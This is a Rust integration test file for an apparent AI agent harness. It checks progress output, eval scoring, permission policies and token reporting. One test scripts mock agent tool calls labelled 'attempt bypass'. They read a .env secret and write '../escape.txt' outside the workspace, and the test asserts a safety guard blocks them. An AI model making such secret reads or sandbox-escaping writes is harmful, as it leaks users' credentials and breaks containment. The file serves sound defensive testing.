    let out_off = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "check no progress", "--workdir"])
        .arg(&ws)
        .args(["--mock-script"])
        .arg(&script)
        .args(["--json", "--no-progress"])
        .run();
    assert!(out_off.success);
    let _ = out_off.parse_json();
    assert!(
        !out_off.stderr.contains("[qioqio]"),
        "--no-progress must suppress stderr progress: {}",
        out_off.stderr
    );

    // 3. eval --json --progress: valid JSON on stdout, eval summary on stderr
    let eval_script = MockScriptBuilder::new()
        .push_text("worker", "ok")
        .write_to(&dir, "eval_m.json");
    let suite = EvalSuiteBuilder::new("v011-progress-eval")
        .add_task(EvalTaskSpec {
            id: "case_1",
            profile: "general-collab-proposal",
            model_profile: "claude",
            prompt: "eval progress task",
            mock_script: &eval_script,
            repeats: 1,
            required_files: &[],
        })
        .write_to(&dir, "suite.json");
    let out_eval = HarnessCmd::new(&dir)
        .args(["eval", "--suite"])
        .arg(&suite)
        .args(["--json", "--progress"])
        .run();
    assert!(out_eval.success, "eval --json --progress failed: {}", out_eval.stderr);
    let eval_val = out_eval.parse_json();
    assert_eq!(eval_val["pass_at_1"].as_f64(), Some(1.0));
    assert!(out_eval.stderr.contains("[qioqio] eval task=case_1"));
    assert!(out_eval.stderr.contains("[qioqio] eval suite=v011-progress-eval"));
}

#[test]
fn final_reg_b1_code_mode_and_batch_enforce_m10_onion_chain() {
    let parent = TestDir::new("b1_codemode_onion");
    let ws = parent.mkdir("ws");
    parent.write_file("ws/.env", "SECRET_CM_E2E=TOP_SECRET_E2E_777\n");
    let outside = parent.path().join("escape.txt");

    let overlay = write_overlay_toml(
        &parent,
        "cm.toml",
        r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[plugins.config.m10_safety_guard]
require_hitl_for_high_risk = false
"#,
    );

    let cases = [
        (
            "cm_env",
            "code_mode",
            json!({"steps": [{"tool": "read", "args": {"path": ".env"}}]}),
        ),
        (
            "cm_esc",
            "code_mode",
            json!({"steps": [{"tool": "write", "args": {"path": "../escape.txt", "content": "pwn"}}]}),
        ),
        (
            "batch_env",
            "code_mode_batch",
            json!({"steps": [{"tool": "read", "args": {"path": ".env"}}]}),
        ),
        (
            "batch_esc",
            "code_mode_batch",
            json!({"steps": [{"tool": "write", "args": {"path": "../escape.txt", "content": "pwn"}}]}),
        ),
    ];

    for (cid, tool_name, targs) in cases {
        let sess_dir = parent.mkdir(&format!("sess_{cid}"));
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt bypass",
                vec![tool_call(cid, tool_name, targs)],
            )
            .push_text("worker", "blocked")
            .write_to(&parent, &format!("m_{cid}.json"));

        let out = HarnessCmd::new(&parent)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "codemode onion check", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(!outside.exists(), "{cid}: escape.txt must never be created");
        assert!(!out.stdout.contains("TOP_SECRET_E2E_777"));
        assert!(!out.stderr.contains("TOP_SECRET_E2E_777"));
        let events_raw = std::fs::read_to_string(sess_dir.join("events.jsonl")).unwrap();
        assert!(!events_raw.contains("TOP_SECRET_E2E_777"));
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        let m10_block = events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                && e.pointer("/payload/plugin_id").and_then(Value::as_str)
                    == Some("m10_safety_guard")
        });
        assert!(
            !out.success || m10_block,
            "{cid}: expected fail-closed error or m10_safety_guard hook_decision block"
        );
    }
}

#[test]
fn final_reg_b1_code_audit_approve_safe_and_blackboard() {
    let mock_acp = mock_acp_agent_path();
    let dir = TestDir::new("b1_audit_safe_bb");
    let ws = dir.mkdir("ws");
    dir.write_file("ws/lib.rs", "pub fn audit_me() {}\n");
    let sess_dir = dir.mkdir("sess");

    let overlay = write_overlay_toml(
        &dir,
        "audit_bb.toml",
        &format!(
            r#"
[scenario]
topology = "single"
default_role = "reviewer"

[sandbox]
kind = "local"
writable_paths = []
read_only_rootfs = true

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[roles.reviewer]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_and_blackboard"
"#,
            mock_acp.display()
        ),
    );
    let cases = json!([
        {"id": "ok-read", "title": "read_file lib.rs", "name": "read_file", "kind": "read", "locations": ["lib.rs"], "rawInput": {"path": "lib.rs"}},
        {"id": "ok-bb-write", "title": "bb_write finding", "name": "bb_write", "kind": "other", "rawInput": {"key": "finding/1", "value": "ok"}},
        {"id": "ok-bb-claim", "title": "bb_claim_intent", "name": "bb_claim_intent", "kind": "other", "rawInput": {"key": "task/1", "owner": "reviewer"}},
        {"id": "deny-ws-write", "title": "write_file lib.rs", "name": "write_file", "kind": "edit", "locations": ["lib.rs"], "rawInput": {"path": "lib.rs"}},
        {"id": "deny-exec", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo hi"}}
    ]);
    let prompt = format!("[perm_cases:{cases}]");
    let out = HarnessCmd::new(&dir)
        .args(["run", "--profile", "code-audit", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", &prompt, "--workdir"])
        .arg(&ws)
        .args(["--session-dir"])
        .arg(&sess_dir)
        .arg("--json")
        .run();
    assert!(out.success, "code-audit approve_safe_and_blackboard failed: {}", out.stderr);
    let val = out.parse_json();
    let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
    let map: std::collections::BTreeMap<String, String> = parsed["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            (
                r["id"].as_str().unwrap().to_owned(),
                r["optionId"].as_str().unwrap().to_owned(),
            )
        })
        .collect();
    assert_eq!(map["ok-read"], "allow-once");
    assert_eq!(map["ok-bb-write"], "allow-once");
    assert_eq!(map["ok-bb-claim"], "allow-once");
    assert_eq!(map["deny-ws-write"], "reject-once");
    assert_eq!(map["deny-exec"], "reject-once");
}

#[test]
fn final_reg_b1_acp_progress_real_tool_duration_and_tokens() {
    let mock_acp = mock_acp_agent_path();
    let dir = TestDir::new("b1_acp_progress");
    let ws = dir.mkdir("ws");
    dir.write_file("ws/lib.rs", "pub fn x() {}\n");
    let sess_dir = dir.mkdir("sess");

    let overlay = write_overlay_toml(
        &dir,
        "acp_prog.toml",
        &format!(
            r#"
[scenario]
topology = "single"
default_role = "worker"

[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "echo"]
adapter_name = "mock-acp"
"#,
            mock_acp.display()
        ),
    );
    let out = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "[tool_name:audit_scan] [sleep_ms:25] [usage:120,45,30]", "--workdir"])
        .arg(&ws)
        .args(["--session-dir"])
        .arg(&sess_dir)
        .args(["--json", "--progress"])
        .run();
    assert!(out.success, "acp progress failed: {}", out.stderr);
    let val = out.parse_json();
    assert_eq!(val["usage"]["input_tokens"].as_u64(), Some(120));
    assert_eq!(val["usage"]["output_tokens"].as_u64(), Some(45));
    assert_eq!(val["usage"]["cached_tokens"].as_u64(), Some(30));
    assert!(
        out.stderr.contains("[qioqio] step=1/"),
        "expected step=1/... in stderr: {}",
        out.stderr
    );
    assert!(
        out.stderr.contains("tool=audit_scan ok"),
        "expected real tool name audit_scan in stderr: {}",
        out.stderr
    );
    assert!(
        !out.stderr.contains("tool=acp_tool"),
        "must not emit fallback acp_tool: {}",
        out.stderr
    );
    assert!(
        !out.stderr.contains("(0ms)"),
        "expected non-zero tool duration in stderr: {}",
        out.stderr
    );
    assert!(
        out.stderr.contains("tokens: 120 in (30 cached) / 45 out"),
        "expected real token summary in stderr: {}",
        out.stderr
    );
}
